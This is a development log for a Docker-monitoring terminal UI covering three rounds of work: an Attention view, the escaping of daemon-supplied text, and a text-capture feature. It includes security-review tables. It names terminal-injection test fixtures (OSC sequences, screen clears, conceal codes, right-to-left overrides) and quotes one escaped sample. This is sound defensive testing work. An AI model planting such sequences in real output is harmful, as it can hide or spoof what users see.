## Round twenty-seven — the Attention view

The brief was the OpenSpec change `add-attention-view`: `H` covers the desk with one screen that
answers, for every daemon of the session, the question an operator asks first — is anything
wrong anywhere? It was applied without the owner in the loop ("where you would ask, decide and
record"), with the instruction to test and review it as QA and security would, and that
vulnerable code is not acceptable. The change's decisions D1–D11 (design.md) were implemented
as written; AT1–AT5 restate them against the code, AT6–AT15 are what was decided where the plan
left room or met the code, AT16 is the review — which changed more than one of them — and AT17
what was run.

Two facts shape it. The container list says a container's state and health, and nothing about
*why* it stopped: an exit code, an OOM kill and a restart count each cost one inspect. And the
session's rule until now was that an unfocused daemon is asked for nothing but its events and a
ping. The view is the first thing allowed to read another member's lists — and only while it is
on screen.

### AT1 — A pure package holds the ladder (D4)

`internal/attention` takes a container list and whatever inspect details have been read, and
returns rows and counts. No engine, no terminal, no clock. `Classify` is the ladder — dead,
restarting, exited (by its code), paused/removing, created, running+unhealthy, running+restart
count, running+healthy, unknown — and the first rule that matches decides, so a paused container
whose probe failed is not a problem and an unhealthy one that also restarted is listed once.
`Build` orders the needs-you rows restarting, unhealthy, dead, then failed exits newest first;
watch rows after; everything else is a count. `FlapThreshold` (3) is the one constant.

### AT2 — The reads are the session's, and end with the view (D2, D3, D5, D6)

`session.Attention` is one open view's read run. Per connected member: one
`GET /containers/json`, then one inspect per candidate (`attention.Candidates`), a few at a
time, every answer published under one mutex with a version counter the frame tick looks at.
`Sync` — called on each frame while the view is open — follows the session (a member added,
lost, removed, given a new engine) and each member's event ring from the position it had when
the view opened; it starts a read only when one is due. Nothing is periodic: a view left open
on a quiet session sends no request (`TestAttentionQuietViewSendsNothing`, and the real binary
in `TestAttentionAcrossDaemons`). `Close` cancels the run's context; the session's own `Close`
ends any run still open before it releases the engines.

Jobs are not used (D5): a glance should not fill the Jobs ledger, and no Bubble Tea message
carries a result — the rule that live data is not message traffic holds.

### AT3 — The focused daemon's block is the desk's own list (D2)

`Seed` hands the run the Containers list the desk already holds, with the time it was answered
(`Model.listAt`, new): the block is whole on the frame of the key, says *the desk's list*, and
its first read asks for the details only — no list request reaches the focused daemon on open.
With that list not loaded, the view reads the daemon itself, like any other member. `r` reads
every member, the focused one too.

### AT4 — The view: Space's shape, the session's scope (D1, D9, D10, D11)

`internal/ui/attention.go`. `H` opens it from any pane and saves pane, kind and highlight; `H`
or Esc puts them back. One block per member, focused first: a heading (name, state, link tag,
context, engine), the endpoint on a line of its own (its middle gives way when it is longer
than the line; never an end), then totals with the read time and its age, the rows, and the
counts line. When nothing is listed anywhere the view says so once, for the session; a block
that is clear beside one that is not says so itself. The view is carried across a focus change
(`switchTo` keeps `at`): it is the session's, not one daemon's.

### AT5 — The ambient cue counts only what the list is sure of (D8)

`attention.Certain` — dead, restarting, running and unhealthy — is the subset of needs-you that
costs nothing; it is defined through `Classify`, so the cue and the view cannot disagree. The
count is in the Containers title and the Kinds pane, each time naming `H`.

### AT6 — Decided: what is not inspected is in no class

The spec says a class that needs a detail waits for it. Taken strictly, that covers a running,
healthy container too: until its restart count is read it may be *watch*, so it is not *fine*.
`Classify` returns `Reading` for it, and when the reader stops at its bound — or an inspect
fails — the container is counted as **not inspected** (or **could not be inspected**), never
as fine. The price is a count that looks worse on a very large daemon; the alternative was a
"fine" the view had not earned.

The bound is 200 inspects per daemon per read, four at a time, exited containers first (a
failure may hide there), then restarting and dead (the reason of a problem already listed),
then running (the restart count). A running, unhealthy container is not inspected at all: its
class is settled, and its row shows the daemon's own status text.

| Considered | Why not |
| --- | --- |
| Count an uninspected healthy container as fine | a claim about restarts that were not read |
| No bound | a daemon with thousands of containers would be sent thousands of requests per event |
| Running containers first | flapping is a watch; a failed exit is a needs-you |

### AT7 — Decided: a re-read keeps a detail until its own answer replaces it

On a re-read the new list is published at once and every candidate is inspected again. A detail
read before is kept for a container still in the state it was read in, until this read's answer
for it arrives; a candidate beyond the bound loses its detail. Without this, every exit on a
daemon made all of its rows blink through "reading" on each event. The block says it is reading
throughout. (The review narrowed this — AT16, finding 5: nothing is kept for a container an
event has named.)

### AT8 — Decided: an OOM kill needs you whatever its exit code

D4 says "exited with a known non-zero code → needs you (OOM named)". An exited container the
daemon marks OOM-killed is needs-you even if its code reads 0: the kernel killed it.

### AT9 — Decided: a daemon that connects while the view is open is read once

The spec names three occasions for a read: open, `r`, and an exit/OOM/health event. A member
that connects — for the first time, or again after a loss — while the view is open has no rows
to show; reading it once is "read every connected member once" applied to the moment it
becomes one. It is not a poll: nothing follows it but the member's own events.

### AT10 — Found: a container that recovers is not re-read

A `start` is not an exit, an OOM kill or a health change, and the spec says a daemon is re-read
*only* for those. So a container listed as restarting, or exited with a failure, that starts
again stays listed as it was read until the next telling event on that daemon or `r`. The
block's read time and age say how old the row is, and README says it in so many words. Adding
`start` to the list is a one-line change in `session.tells`; it was left out because the spec
is explicit, and a busy daemon's starts would multiply the reads.

### AT11 — Decided: the gap is counted from a read's end, too

"At most one read per member per second" is enforced against both the last read's start and its
end: a read that takes two seconds is not followed by another the instant it finishes. `r`
goes through the same gate, so a held key is at most one read a second per daemon. An event
that arrives during a read marks the member stale again; one read follows, after the gap.

### AT12 — Decided: Enter's failure is decided by a list asked after the key

D7: focus, wait up to `JumpWait`, select; on failure say so and go back. Waiting the whole two
seconds for a container that is plainly gone is slow, so the wait ends as soon as a Containers
list *requested after the key* (`Model.listAsked`, new) answers without the container. A jump
within the focused daemon changes nothing until it lands; one to another daemon focuses it,
and on failure focuses the previous one again with its pane and kind, and its highlight once
its list is back. A member that is not connected is never focused: the view stays open and says
why. Any key or click while a jump waits drops it — nothing moves a highlight, let alone the
focus, under what the operator does next.

### AT13 — Decided: the STATE cell never costs the list a column

`● running · unhealthy` is 21 cells against the column's 10. Where that would drop a column the
list had, or squeeze NAME below 16 cells, the cell is drawn short — `● unhealthy`: the glyph
still says running — and the list keeps the layout it had (changing the Containers list was a
non-goal). The row is warning-toned when the reported health is not healthy; no word is ever
drawn that the daemon did not send, and the filter matches the cell, so `/unhealthy` works.

### AT14 — Decided: the Kinds cue is two lines under the counts, not in the entry

D8 puts the count "in the Kinds entry". At 80 columns the entry has 16 cells: `▸ Containers 12`
leaves no room for a marker. The count is drawn in the Kinds pane's own summary, under
running/paused/stopped: `▲ 3 need you` / `H reads more`. The Containers title carries the long
form when it fits — `3 need attention — H reads exit codes and restarts too` — and shorter ones
that still name `H` when it does not; the filter in the title wins the room over the count.

### AT15 — Decided: everything a daemon says is drawn escaped, and bounded

A daemon chooses its container names, images, labels, health word, status text and inspect
error. In the view all of them pass `escape.Name`; prose (status, error, reason) is cut at 400
bytes on a character boundary before it is laid out, and a block lists at most 500 rows,
counting the rest in a line. The status line's messages about a jump are built from the same
escaped names. `TestAttentionDrawsHostileTextAsText` seeds an OSC title sequence, a screen
clear, a newline, a right-to-left override and a 5000-byte error, and checks the raw frame.

### AT16 — The review: what an independent read found, and what was done

The change was reviewed twice: by its author as it was written, and — with the code and the
spec but none of the author's conclusions — by an independent reviewer holding it to one threat
model: **a daemon of the session may be hostile.** It chooses its container names, images,
labels, state and health strings, status prose, inspect errors and events, how many containers
it reports, and whether a request answers at all. The operator's terminal and the other daemons
must be safe from it; the view must only read.

Nothing critical; no data race, deadlock, leak of a read past `Close`, or path to a mutation.
What it did find, all fixed in this round, each with a test:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | **High, and older than this change — but Enter led straight to it.** The Containers list drew a daemon's name, image, state and status unescaped; a hostile name was escaped in the view and raw on the desk the jump landed on | The container rows escape every daemon string at the source (`ensureRows`: cells and the row's name, which titles the Details pane and is named in messages and confirmations). And **every frame passes a guard on its way out** (`guard.go`): a line keeps its characters and its colour sequences, and loses everything else that takes no cell — control characters, a newline inside a line, C1 controls, bytes that are no character, and every escape sequence but SGR, whole. That covers what no one escaped, anywhere in the desk, in one place (`TestGuardLine`, `TestGuardLeavesTheDesksOwnFramesAlone`, `TestDeskDrawsHostileContainerTextAsText`, and the successful-jump half of `TestAttentionDrawsHostileTextAsText`) |
| 2 | Medium: the new `stateCell` escaped the health and not the state beside it | both go through `daemonWord`: escaped, and bounded to 16 cells |
| 3 | Medium: a jump ended by a key or a click was given up silently, and the key then acted on whatever row was highlighted — `d` typed after Enter could open a confirmation for another container | the event that ends the wait is used up and says so (`dropAttentionJump`); when the focus had moved, the message says it stays there (`TestAttentionJumpIsDroppedByAKey`) |
| 4 | Medium: a list naming one container ID twice trapped the cursor on its first row | the view keeps one container per ID, and none without one (`convertContainers`) |
| 5 | Medium: a detail carried across a re-read could class a container on stale evidence — exited 0, ran again, exited 1, and "not a problem" until its inspect landed, which a slow daemon can stretch to minutes | AT7 is narrowed: a detail is carried only for a container **no exit, OOM or health event has named** since it was read (an exit code and a restart count change only through an exit); when events were lost from the ring, nothing is carried. And an inspect that describes a container in another state than the list did puts it in no class and asks for one more read — one, flagged as a follow-up, so a daemon whose answers never agree is read twice and not for ever (`TestAttentionDoesNotClassifyOnAStaleDetail`, `TestAttentionListAndInspectDisagree`) |
| 6 | Low–medium: per-frame work and memory grew with whatever a daemon reported: every block was rebuilt and sorted on every answer, and names and images were measured unclipped | a list's first 5000 containers are looked at and the rest counted as *not looked at*, in no class; every string kept of a container is cut at 256 bytes; a member's block is rebuilt only when what it is built from changed (`TestConvertContainersBoundsADaemonsList`, `TestAttentionListBeyondTheBoundIsCounted`, `TestAttentionSaysWhatWasNotLookedAt`) |
| 7 | Low: one container's health string could widen STATE until every other column was dropped | `daemonWord`'s bound (`TestClipText`) |
| 8 | Low: Enter could act on a highlighted row that had been scrolled out of view | Enter lays the view out first; a row off screen is brought back, and only the next Enter goes to it (`TestAttentionEnterNeedsItsRowOnScreen`) |
| 9 | Low: a run closed by the view was no longer known to the session, so a session closing right behind it did not wait for its reads | the run stays registered until its reads have ended (`TestSessionCloseWaitsForAClosedRun`) |
| 10 | Low: README said no other key does anything in the view (`q`, `?`, `T` and the movement aliases do), and that a *key* cancels a waiting jump (a click does too) | both texts corrected, and the help with them; the documented bounds are asserted against the constants (`TestAttentionIsDocumented`) |
| 11 | Info: `Refresh` did not move the version, so "reading" could lag a second; a jump whose daemon lost focus did not say who has it now | both done |

**The frame guard is scope this change did not have.** It touches every screen, not one view.
It was added because the alternative was to ship a key whose happy path ends on a screen a
daemon could drive the terminal from, and because escaping string by string — the desk draws
hundreds — is how the hole came to exist. It removes only what the layout already counted as
zero cells, so no line changes width; the desk's own frames pass it unchanged, which a test
checks at both sizes across every view and kind. It is the last line, not the escaping: a
string only the guard caught is drawn with its sequences gone, not shown as `\x1b…`. Details'
Info tab and the dialogs still draw container strings unescaped *underneath* it — harmless
now, and worth escaping properly in a round of their own.

Stated as limits, not fixed. A colour sequence (SGR) inside a string the desk does not escape
still reaches the terminal. **Corrected in round twenty-eight:** this entry used to say such a
sequence "can colour text, not move, hide or forge it". Move, invent and forge were right; hide
was wrong. What survives the guard is colour, attribute *and conceal*: SGR 8 hides the text
after it, and so does a foreground equal to the background. So the limit is: a string only the
guard met **cannot move, invent or forge; it can hide** — the rest of the line it is on, and,
as the guard then stood, every following line until the desk's next reset. Round twenty-eight
escapes those strings where they are drawn and ends every such line with a reset (ED1, ED7
below); the guard's keep-rule itself is unchanged — the guard's line
is "nothing that acts", and SGR is what the desk's own styling is made of. A hostile daemon can
still lie in what it *says*: report a failing container as healthy, or send no event. The view
shows what was read and when; it cannot show what a daemon withholds. And the view has never
been pointed at a real daemon: every read in this round was answered by the fake.

It confirmed as sound: every string the view draws is escaped or clipped; the session code
issues only `Containers` and `InspectContainer`; no key or click in the view reaches an action;
a pending jump and a dialog cannot coexist; the lock order (`Attention.mu` before a member's or
a ring's lock, never with `Session.mu` held); the `seq` check before every publication; one
read per daemon per gap for `r`, events, a lost ring and a reconnect alike; inspects never past
the bound; the counts partition the total; `Certain` agrees with `Classify`.

### AT17 — Round twenty-seven: what was run

See docs/TESTING.md, round twenty-seven, for the commands and their results.

## Round twenty-eight — a daemon's text, drawn as text

OpenSpec change `escape-daemon-text` (capability `terminal-safety`). The instruction for the
round: apply the change as written, working autonomously — "where you would ask, decide and
record" — and test and review it as QA and security would; vulnerable code is not acceptable.
The change's decisions D1–D10 (design.md) were implemented as written except where ED2, ED4
and ED10 say otherwise; ED1–ED14 are what was decided where the plan left room or met the
code, ED15 is the review, and ED16 what was run.

The debt it pays is the one AT16 named and left: Details › Info and the dialogs drew a daemon's
strings raw, with the frame guard as the only thing between them and the terminal — and the
guard keeps colour, and colour can hide (AT16's limit is corrected in place, above).

### ED1 — The rule, and where it is written

A value is escaped when it becomes drawn text, never when it becomes a request or a
comparison; one layer escapes a value, once, and it is the layer that composes the string. It
is the package documentation of `internal/ui` and of `internal/plan` (`go doc` prints it), and
the helpers that apply it are in one file each: `internal/ui/esc.go` (`esc`, `escID`,
`escJoin`, `escErr`) and `text`, `shortID`, `textList`, `shownMessage` in `internal/plan`. The
mapping is `escape.Name` everywhere — the one the exports and the Files tree already used.

### ED2 — Decided: a plan's display fields are text from the moment the plan is built

D2 says a step's `Name` "keeps its raw bytes" and is escaped "when [the plan] composes a
description"; task 5.1 says the dialog draws "the plan's already-escaped strings without
escaping them again". Both cannot be literally true of `Step.Name`, which the dialog draws
directly. And the code was already of two minds: the copy-in and tag plans escaped their
targets when built, the image copy left its target raw for the UI to escape, and `describe`
escaped some step names and not others.

Decided for the tasks' reading, which is also the safer one: **every string a `Plan` shows is
escaped by the constructor that sets it** — `Title`, `JobTitle`, `JobTarget`, `Target`,
`Effects`, `Warnings`, `Blockers`, `Skipped`, a step's `Name`, `OtherName`, `Detail` and
`FailNote`, a `NotApplicable`'s reason, the errors `plan` returns and every line `Execute`
logs. What is sent stays raw in its own fields (`Step.ID`, `Other`, `Rename`, `Pin`, `Copy`,
`Create`, `Clone`, `Plan.PinRef`). The dialog, the Jobs pane and the status line draw a plan's
strings as they are; `describe` no longer escapes a step's name a second time, and the UI no
longer escapes an image copy's job target. D2's intent — raw bytes are what is sent and
compared, and one struct carries both — holds; only which field carries which changed.
`TestStepDescriptionsAreEscapedOnce` counts backslashes: two for one, and four if anyone
escapes again.

### ED3 — Found: only the Containers list was escaped

The proposal says the lists pass names through `escape.Name`. That was true of Containers
(round twenty-seven). The Images, Volumes, Networks and Compose rows drew the daemon's
repository, tag, driver, scope, subnet, project and working directory raw. They are escaped
now, in `ensureRows`, and **a row's `name` is text for every kind**: it titles the Details
pane and the action menu and is named in messages, and nothing compares or sends it — the
row's identifiers (`containerID`, `imageRef`, `volume`, `networkID`, `project`) do that. Three
sites that escaped an image row's name a second time (save, tag, copy) no longer do.

### ED4 — Decided: an error's daemon text is escaped where the error becomes text

D5 lists "daemon error prose" as untrusted, and the proposal changes no engine method. So
`engine.Error.Msg` stays the daemon's bytes, as before, and the site that turns an error into
a drawn string escapes it — the convention the push, tag and image-copy code already
followed. `plan.shownMessage` does it for a job's log and error (an error the plan composed is
text already and is returned as it is); `ui.escErr` for an inspect, a list, a statistics or a
log-stream failure; `stateErr` for "could not read the daemon's current state"; and a job of
the desk's own (analysis, comparison, read) has its returned error made text by `textJob`,
which escapes the engine message inside it and nothing around it. `TestDaemonRefusalIsEscapedInTheJob`
fails a stop with a refusal carrying conceal, a backslash and an OSC and reads the job.

### ED5 — Found: a byte that is not UTF-8 cannot arrive through the Engine API

The fixture seeds a working directory with a `\xff` in it, as task 1.1 asks. JSON cannot carry
it: the daemon's encoder — and any decoder — puts U+FFFD in its place, so the engine's decoded
value never holds the byte, hostile daemon or not. `TestHostileFixtureReachesTheDecodedTypes`
asserts exactly that (the seeded value has the byte; the decoded one has U+FFFD) and prints
every field. Where such a byte *can* arrive — an archive's entry names, a process table —
`escape.Name` names it (`\xff`), which `TestNameIsInert` and the forensics tests cover.

### ED6 — D7 as built: a reset only where a line ends with an attribute set

`endLine` appends `ESC[0m` to a guarded line whose last colour sequence is not a reset
(`ESC[m` or `ESC[0m`, nothing else counts — `ESC[0;8m` leaves conceal set and gets one). A
line with no colour sequence, or one that already ends reset — how every line the desk styles
ends — is written unchanged, so the desk's own frames are byte for byte what they were
wherever they already closed their styles. `TestGuardLeavesTheDesksOwnFramesAlone` asserts it
either way: each line is unchanged and ends with nothing set, or is unchanged plus the reset
and needed it; any other difference fails. `TestGuardEndsEveryColouredLineWithAReset` is the
concealed case; it fails against round twenty-seven's guard.

### ED7 — Decided: the Inspect tab uses JSON's own escapes

The Inspect tab draws the daemon's document, not a value out of it. `escape.Name` would double
every backslash of the JSON and show a different document. So a character that could act or
reorder — DEL, a C1 control, a format character such as U+202E — is written as JSON's
`\uNNNN`, which is the same document, and a byte that is no character as U+FFFD. Found by the
sweep: the right-to-left override in the fixture's command passed through the tab untouched,
because JSON allows it raw and the guard does not remove characters.

### ED8 — Decided: what "operator input drawn back" means for a text input

The inputs are Bubbles' `textinput`, which drops every control character before it holds one:
an ESC cannot be typed or pasted into a form (asserted in
`TestCopyInDrawsTypedPathsAsTextAndSendsThemRaw`). What it keeps is a backslash and the
characters that draw nothing and reorder. So: the **editing line** echoes the keystrokes, with
a reordering character shown as `\u202e` and a backslash left as one (`escInput`) — doubling it
there would show the operator something they did not type; and wherever the desk **draws the
value back** — the resolved path, the confirmation, the status line, the job — it is
`escape.Name`. The request carries what was typed.

### ED9 — Decided: a typed confirmation is compared as it is shown

The spec: "a confirmation that requires typing SHALL compare against the text it shows".
Every word a plan sets is a fixed verb, a count or a tag the plan has validated, so shown and
raw are the same string (`checkPlan` asserts it for every plan over the fixture). The dialog
nevertheless draws and compares `escape.Name(Word)` (`typedWord`), so that the two can never
come apart.

### ED10 — Found, and outside the proposal's list: Findings and its export

The proposal's Impact names `ui`, `plan` and `fakeengine`. Findings needed `internal/forensics`
and one function of `internal/report`:

- **Live findings named the container raw.** `forensics.LiveFindings` wrote a container's
  name, state and port protocol into a finding's subject and evidence as the daemon sent them:
  drawn raw in the Findings row and detail block, with only the guard behind them. (The export
  was not a hole: the JSON format encodes control characters and the text format escaped each
  field as it wrote it.) They are escaped where the sentence is written.
- **One mapping.** Findings text went through forensics' own `sanitize`, which replaced what it
  did not like with `?` — inert, but it dropped the byte, and the spec asks that every byte be
  accounted for and that screen and export agree. `sanitize` is now a bounded `escape.Name`;
  `builder.add` escapes a finding's path and only bounds its evidence, which is composed of
  parts that are text already. A revealed secret keeps the old inert mapping (`inertValue`):
  it is contents, read to be recognised, and must not gain a backslash.
- **The text export** wrote finding fields through a second escape (`oneLine`), which would now
  double each backslash and make the file differ from the screen. Finding fields go through
  `textField`: written as they are, with a control character that slipped in still written as
  an escape. `TestFindingsExportSaysWhatTheScreenSays` and
  `TestFindingsDrawHostileArchiveNamesAsText` hold the two together, the second over an archive
  whose entry names carry conceal, a backslash and an override, with a secret beside them that
  stays masked.

### ED11 — Decided: Images › Info does not gain a labels section

Task 2.2 escapes "the image Info fields — references, labels, …". Images › Info draws no
labels, and never did. Adding a section for them was tried and taken out: the demo's images
carry labels, so it changed a captured screen (`02-images`), and the change's design and task
6.2 both say the screens stay as they are. So there is nothing of an image's labels in Info to
escape. They are drawn in one place, the Inspect document, with JSON's own escapes (ED7):
`TestInfoDrawsHostileTextAsText` reads the fixture's `maintainer` label there, as
`ops\u001b[8mhidden-maintainer`. The references, the platform, the command, the working
directory, the user, the exposed ports and the containers using the image are escaped.

### ED12 — Found: three older sanitisers that dropped bytes

`oneLine` (the Processes table, the Declared rows, the Changes tab) stripped escape sequences
and turned control characters into spaces: lossy, and it let a right-to-left override through
(the sweep found the fixture's command in the Processes tab). It is gone; those cells are
`escape.Name`. An identifier's short form (`engine.ShortID`) was drawn raw throughout — an ID
is the daemon's to choose too — and goes through `escID` / `shortID`.

### ED13 — What proves it (D9), and how it is built

`internal/ui/hostile_test.go`. The check is made on the frame **before the guard**
(`bench.inert`): no line may hold anything the guard would remove, the fixture's conceal or
colour sequence, or a reordering character — so a string drawn raw fails even though the guard
would have made it harmless — and then on the written frame, and on its geometry. Over that:
Info for all five kinds at 120 and 80 columns with the literal escaped text; every tab of
every kind, the action menu and every action's first dialog; confirmations, the status line
and the job for a stop, a removal, a selection, two prunes, a project stop, a disconnect; the
connect, disconnect, daemon and image-copy pickers; the Events pane with hostile actions and
attributes (toned and laid out by the raw action); Space, Attention, Files and analysed
Findings; a re-create's confirmation; the copy-in form; colour disabled. `internal/plan`'s
`hostile_test.go` walks every plan constructor over the fixture and checks every shown string
and every sent identifier.

### ED14 — Stated as limits

- **A site the sweep does not reach is not proven.** The reader's contents and log lines are
  not names and keep their own treatment (D5). Text that comes from a *registry* — the
  Upstream tab's reasons, the repository browser — keeps `freshness.Sanitize` (inert, lossy)
  and tag names the registry package validates; it was not converted, and a hostile registry
  is not this change's threat model.
- **The guard still keeps colour.** A string nobody escaped can colour or conceal the rest of
  its own line. It cannot reach the next one.
- **A hostile daemon can still lie in what it says**, as AT16 notes.
- The header's endpoint, context and link label are this machine's configuration, not a
  daemon's; they are escaped all the same.

### ED15 — The review: what an independent read found, and what was done

The change was reviewed twice: by its author as it was written, with the sweep of ED13 as the
instrument — which found raw draws in the Changes, Processes, Inspect, Findings, Declared,
Space, Files and export views that reading alone had missed — and, with the code and the spec
but none of the author's conclusions, by an independent reviewer holding it to the one threat
model: **a daemon of the session may be hostile.**

Nothing critical. It confirmed as sound: the guard (`sgrLen`, `isSGRReset`, `endLine` — only
`ESC[m` and `ESC[0m` close a line, `ESC[0;8m` and the colon forms do not, nothing but SGR
keeps its ESC, and the reset cannot be cut off or change a width because the guard runs once,
after all layout); `jsonText`; the text inputs; the typed confirmation (every `Plan.Word` is a
fixed verb, a count, a validated tag or a hex ID); every plan string it traced, escaped
exactly once, with `ID`, `Other`, `Rename`, `Copy`, `Create`, `Clone` and `Pin` raw; Details ›
Info for all five kinds, the lists, Events, pickers, Jobs, the header; `row.name`; and that
the `sanitize` change breaks no comparison in forensics.

What it found — every one where the fixture's sweep did not reach — all fixed in this round:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | Medium-high: an **unfocused** daemon's notice (a container's exit, why it cannot be reached, a lost link) was built in `internal/session` from the event's name and exit code, the member's reason and the link's problem, raw, and drawn on the status line | every part is escaped where the notice is written (`TestNoticesNameAHostileContainerAsText`) |
| 2 | Medium: a member's reason — the daemon's own message when it answers the ping and refuses the rest — was drawn raw on the no-daemon screen and in the daemon picker | escaped at both sites (`TestUnreachableDaemonsReasonIsDrawnAsText`: a daemon whose `/info` fails with conceal, a backslash and an override) |
| 3 | Medium, **and this round's own regression**: a private-key finding's evidence carries the key's header line, the file's bytes. Before, `builder.add` sanitised all evidence; ED10 made it bound evidence only, and this one composition had relied on the pass it lost | the header is escaped and bounded where it is taken (`TestEvidenceComposedFromFileBytesIsText`); every other evidence composition was read and is text |
| 4 | Medium: two more "could not read the daemon's …" errors wrapped the daemon's message raw (the build-cache prune's account, a re-create's lists) | both are `stateErr`, as the other two were (`TestReviewFindingsStayFixed`) |
| 5 | Medium-low: the Upstream tab drew the platform the daemon's inspect reports, and the digest of its `/distribution` answer, raw — in the verdict's sentences, the digest lines and the job's log | escaped where they are drawn and logged. No test: the path needs a registry the fake does not model for this case; stated here |
| 6 | Low: `internal/changes` had its own `oneLine` — control characters and some bidirectional ones became spaces (bytes dropped), other format characters passed — for a config's user, working directory, labels, ports and the reference | those are `name`, a bounded `escape.Name`; `oneLine` now only bounds text that is text already (`TestNamesAreTextAndTextIsNotEscapedAgain`) |
| 7 | Low: an SBOM attestation's digest, copied from the archive's index, was drawn raw in the Packages view | escaped where it is drawn. No test: it needs an archive whose index names a blob by a digest that is not one; stated here |
| 8 | Low: **double escapes** — (a) the Changes tab escaped a finding's text the analysis had escaped; (b) `User %q` quoted an escaped user; (c) a command was JSON-quoted and then escaped; (d) the text exports passed the analysis's notes, instructions and unread-layer reasons through a second escape; (e) a job error whose daemon message ends in a backslash could be escaped again | (a) drawn as it is; (b), (c) each argument escaped once, in quotes the desk writes; (d) written through `textField`, which now also writes a reordering character as an escape; (e) `jobErrText` passes over a place where the escaped form already stands and still escapes a raw copy beside it (`TestEvidenceComposedFromFileBytesIsText`, `TestTextFieldWritesTextOnce`, `TestReviewFindingsStayFixed`) |
| 9 | Low: **display text used as identity** — the Changes comparison passed the reference's escaped form to the analyser, which matches it against the archive's own tags; a reference with a backslash would not match (it was the old lossy form before, so this is older than the round) | the analyser is given the reference as the daemon gave it; only the job's title and the messages use the text. No test of its own: the comparison's existing tests pass a clean reference, for which the two are the same string; stated here |
| 10 | Low: an error the engine layer writes about a value before sending it (`not a port: …`) is not an `engine.Error`, so `shownMessage` returned it as written — and on a re-create the value is the daemon's inspect | `sentErr` makes such an error text where the create is sent; a re-create's is always an `engine.Error`, whose message `shownMessage` escapes (`TestSentErrMakesAForeignErrorText`) |
| 11 | Info: the Space view called any volume with a 64-byte name "(anonymous)" and showed 12 bytes of it, where the plans require 64 hex digits | it requires them too |

Left as found, and said: the image text export's `# reference` line goes through the export's
own `oneLine`, which is not `escape.Name` (a format character is written raw; a byte that is
no character becomes U+FFFD) — it predates the round, the JSON document carries the reference
as the daemon gave it by design, and changing the text line alone would make the two formats
disagree; `clip` can end a bounded evidence line in the middle of an escape (cosmetic); a
reordering character in a text input's echo is six cells where the input counted one, so a
long line can be cut at the box's edge (cosmetic); a daemon whose inspect document is not
JSON leaves the Inspect tab on "Loading inspect data…". The repository browser's registry
strings were not audited in depth (ED14).

### ED16 — Round twenty-eight: what was run

See docs/TESTING.md, round twenty-eight, for the commands and their results — including the
one that did not pass as a whole, `make race`, and why that is not this change.

## Round twenty-nine — a pane's text to a file

OpenSpec change `capture-pane-text` (capability `text-capture`). The instruction for the round:
apply the change as written, working autonomously — "where you would ask, decide and record" —
and test and validate it as QA and security would; vulnerable code is not acceptable. The
change's design D1–D9 is implemented as written except where PC8 and PC10 say otherwise.

The gap it closes: the desk runs in the alternate screen, so an inspect document, the log lines
that explain a failure, a process snapshot or a job's output were gone when it closed — the log
buffer earlier still, when the highlight moved. `w` wrote only computed reports.

### PC1 — A capture is the held text, never the drawn frame

**Decided:** each pane hands `W` its own source — Info's summary lines, the inspect document,
the log ring, the event ring, the process snapshot, the Changes and Declared builders run
again, `jobOutput`, the reader's preview — collected when `W` is pressed, as an export's
document is, so nothing that changes behind the dialog changes the file. The mapping from pane
to source is one function per pane in `internal/ui/capture.go`.

**Considered:** capturing `m.frame`. It is a screenshot: clipped to the terminal, styled,
wrapped at whatever width was last drawn, and holding only the rows in view — the spec's two
scenarios (two widths, scrolled back) rule it out.

**Cost:** a rebuilt pane (Changes, Declared) can drift from the view if its builder changes and
this file does not; one test per pane captures at 80 and 200 columns and compares bytes.

### PC2 — Two widths: whole for tables, a page for prose

**Decided:** prose (Changes, Declared) is wrapped at `capture.PageWidth`, 200 columns. Tables
and events are laid out with **no width at all** (PC8). Every line is then made plain and
trimmed on the right.

**Considered:** the terminal's width (two terminals, two files — forbidden by the spec); one
width for everything (200 cuts a `java -cp` command line; 4,096 makes a paragraph one line).

**Cost:** 200 is a judgement. It is one constant, and the header says the file was laid out
for a page.

### PC3 — A capture is not a report (X5 does not bind it)

**Decided:** a capture keeps the daemon's text as the desk holds it — times, container IDs,
command lines, environment variable values — and is a class of its own. X5's rules (no times,
no host paths, no daemon address, no environment values, deterministic bytes) stay the rules of
reports and only of reports. The class is said where consent is given — the dialog's warning
line, before and at `y` — and in the file's own header (`# a capture: … not a report`). The
README has the two classes side by side.

**Considered:** redacting environment values in an inspect capture. That breaks the reason to
keep the document; the operator asked for this file, the dialog says what is in it, and it is
`0600`. A fourth `report.Document` kind: `report`'s documentation promises computed,
deterministic, time-free evidence, which a capture is not.

**Cost:** a capture can hold secrets. Nothing stops an operator from sharing one; the dialog's
sentence is the guard, not a mask.

### PC4 — Inspect is the daemon's document

**Decided:** `json.Indent` of the inspect bytes, no header (JSON has no comments), `.json`, one
trailing newline. A character JSON allows raw in a string but that could act on a terminal or
reorder what is drawn around it — DEL, a C1 control, a format character such as U+202E, a line
or paragraph separator — is written as JSON's own `\uNNNN` (a surrogate pair above the basic
plane), and a byte that is no character as U+FFFD: the same document, as ED7 does on screen.
A document that does not parse is not written, and the status line says so.

**Considered:** the raw bytes, unindented (unreadable, and the screen already indents);
`jsonText`'s lines joined (the same escapes, but tied to the UI package).

**Cost:** `cat file.json` and `jq . file.json` show `\u202e` where the daemon sent the
character. The decoded value is identical.

### PC5 — The export dialog grows a capture, not a second dialog

**Decided:** `exportDialog` carries an optional `*paneCapture` (bytes, format, the `holds`
sentence, the class sentence). With one, there is one format line, `Tab` and the arrows do
nothing, and the bytes are those collected at `W`. Path, `~` expansion, the absolute path at
review, size, mode, the arming delay, `y`, the background write through `report.WriteFile` and
the refusals are the export's own code. The status line says `Saved <format> to <path> (N
bytes, mode 0600).` or `Not saved: <the writer's sentence>.`.

**Considered:** a capture dialog of its own (a second copy of the consent rules, which would
drift — X10's reason for one writer); reusing `Exported`/`Not exported` (a capture is not an
export, and the operator should not confuse the two in the status line).

**Cost:** `exportBody` and `onExportDone` branch on the capture; `captureBody` duplicates the
key/value layout of `exportBody` (twenty lines) rather than parameterise it.

### PC6 — `W`

**Decided:** `W` (`keyCapture`), unbound before, the larger sibling of `w`. It is routed in the
Details key switch before every tab's own keys, in `onEventsKey`, `onJobsKey` and
`onReaderKey`. On Stats, Findings, Upstream and the List it does nothing — no dialog, no
sentence, no action — as the spec says. It is in the help next to `w`, in the footers of the
Details text tabs, the Events and Jobs panes and the reader, and in the README's key table.

**Considered:** `ctrl+s` (flow control in many terminals; the desk's keys are unmodified
letters).

**Cost:** `w` and `W` differ by case and both concern text; the footers say `w wrap` and `W
save text` side by side.

### PC7 — Decided: the entries are PC, not Y

